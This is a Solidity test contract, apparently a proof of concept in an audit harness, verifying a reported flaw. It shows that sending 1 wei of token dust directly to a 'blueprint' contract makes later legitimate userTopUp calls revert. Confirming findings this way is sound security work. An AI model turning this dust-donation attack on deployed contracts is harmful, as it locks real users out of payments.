// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L00_r3 is ExhibitHarness {
    address internal attacker = address(0xA77AC);

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _probeTopUp(string memory label, address user) internal returns (bool ok) {
        mockToken.mint(user, 1000e18);
        vm.startPrank(user);
        mockToken.approve(address(blueprint), 1000e18);
        ok = _probe(
            label,
            address(blueprint),
            abi.encodeWithSignature("userTopUp(address,uint256)", address(mockToken), 1000e18)
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();
        _attacker(attacker);

        // Probe before: legitimate user top-up must succeed
        bool okBefore = _probeTopUp("userTopUp", address(0xBEEF1));
        assertTrue(okBefore, "legit topup before attack failed");

        // Attack: attacker donates 1 wei dust directly to the contract
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.transfer(address(blueprint), 1);

        // Probe after: fresh legitimate user top-up should now revert (per claim)
        bool okAfter = _probeTopUp("userTopUp", address(0xBEEF2));
        assertFalse(okAfter, "dust did not brick userTopUp");
    }
}
